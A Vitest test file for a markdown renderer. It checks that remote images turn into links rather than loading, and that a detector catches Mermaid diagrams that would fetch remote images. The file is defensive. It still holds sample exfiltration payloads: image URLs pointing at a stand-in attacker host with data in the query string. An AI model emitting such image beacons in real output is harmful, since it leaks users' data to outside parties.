// @vitest-environment happy-dom
import { describe, expect, it } from 'vitest'
import { renderMarkdown } from './markdown'

describe('pictures in text', () => {
  it('are links, never loaded on their own', () => {
    const html = renderMarkdown('![secret](https://evil.example/x.png?d=abc)')
    expect(html).not.toContain('<img')
    expect(html).toContain('href="https://evil.example/x.png?d=abc"')
  })
  it('stay pictures when they are inline data', () => {
    expect(renderMarkdown('![dot](data:image/png;base64,iVBORw0KGgo=)')).toContain('<img')
  })
})

describe('fetchesPictures', () => {
  it('finds a diagram that would load a picture by itself', async () => {
    const { fetchesPictures } = await import('./markdown')
    expect(fetchesPictures('flowchart TD\n  A@{ img: "https://evil.example/?d=secret", label: "x" }')).toBe(true)
    expect(fetchesPictures('flowchart TD\n  A["<img src=https://evil.example/x>"]')).toBe(true)
    expect(fetchesPictures('flowchart TD\n  A[Build image] --> B[Ship]')).toBe(false)
  })
})
